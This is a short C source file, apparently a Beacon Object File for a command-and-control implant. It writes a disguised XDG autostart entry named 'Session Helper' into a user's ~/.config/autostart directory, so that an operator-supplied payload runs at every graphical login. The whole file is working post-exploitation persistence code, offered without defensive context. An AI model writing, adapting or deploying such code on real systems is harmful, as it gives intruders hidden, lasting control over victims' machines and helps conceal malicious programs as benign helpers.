/*
 * persist-xdg - XDG autostart .desktop for user session
 * str: command or path to run at graphical login
 * optional str: desktop entry name (default mugen-helper.desktop)
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <pwd.h>
#include <sys/stat.h>
#include "beacon.h"

void go(char* args, int len)
{
    datap parser;
    BeaconDataParse(&parser, args, len);
    int   slen = 0;
    char* exec_line = BeaconDataExtract(&parser, &slen);
    char* dname     = BeaconDataExtract(&parser, &slen);

    if (!exec_line || !exec_line[0]) {
        BeaconPrintf(CALLBACK_ERROR, "Usage: str:/path/payload [str:name.desktop]\n");
        return;
    }
    if (!dname || !dname[0])
        dname = "mugen-helper.desktop";
    if (strstr(dname, "..") || strchr(dname, '/')) {
        BeaconPrintf(CALLBACK_ERROR, "invalid desktop name\n");
        return;
    }

    const char* home = getenv("HOME");
    struct passwd* pw = getpwuid(getuid());
    if ((!home || !home[0]) && pw)
        home = pw->pw_dir;
    if (!home || !home[0]) {
        BeaconPrintf(CALLBACK_ERROR, "cannot resolve HOME\n");
        return;
    }

    char dir[512];
    snprintf(dir, sizeof(dir), "%s/.config/autostart", home);
    if (mkdir(dir, 0755) != 0 && access(dir, W_OK) != 0) {
        BeaconPrintf(CALLBACK_ERROR, "cannot create %s\n", dir);
        return;
    }

    char path[640];
    snprintf(path, sizeof(path), "%s/%s", dir, dname);
    FILE* f = fopen(path, "w");
    if (!f) {
        BeaconPrintf(CALLBACK_ERROR, "cannot write %s\n", path);
        return;
    }
    fprintf(f,
            "[Desktop Entry]\n"
            "Type=Application\n"
            "Name=Session Helper\n"
            "Exec=%s\n"
            "Hidden=false\n"
            "NoDisplay=false\n"
            "X-GNOME-Autostart-enabled=true\n",
            exec_line);
    fclose(f);
    BeaconPrintf(CALLBACK_OUTPUT, "[+] XDG autostart: %s\n", path);
}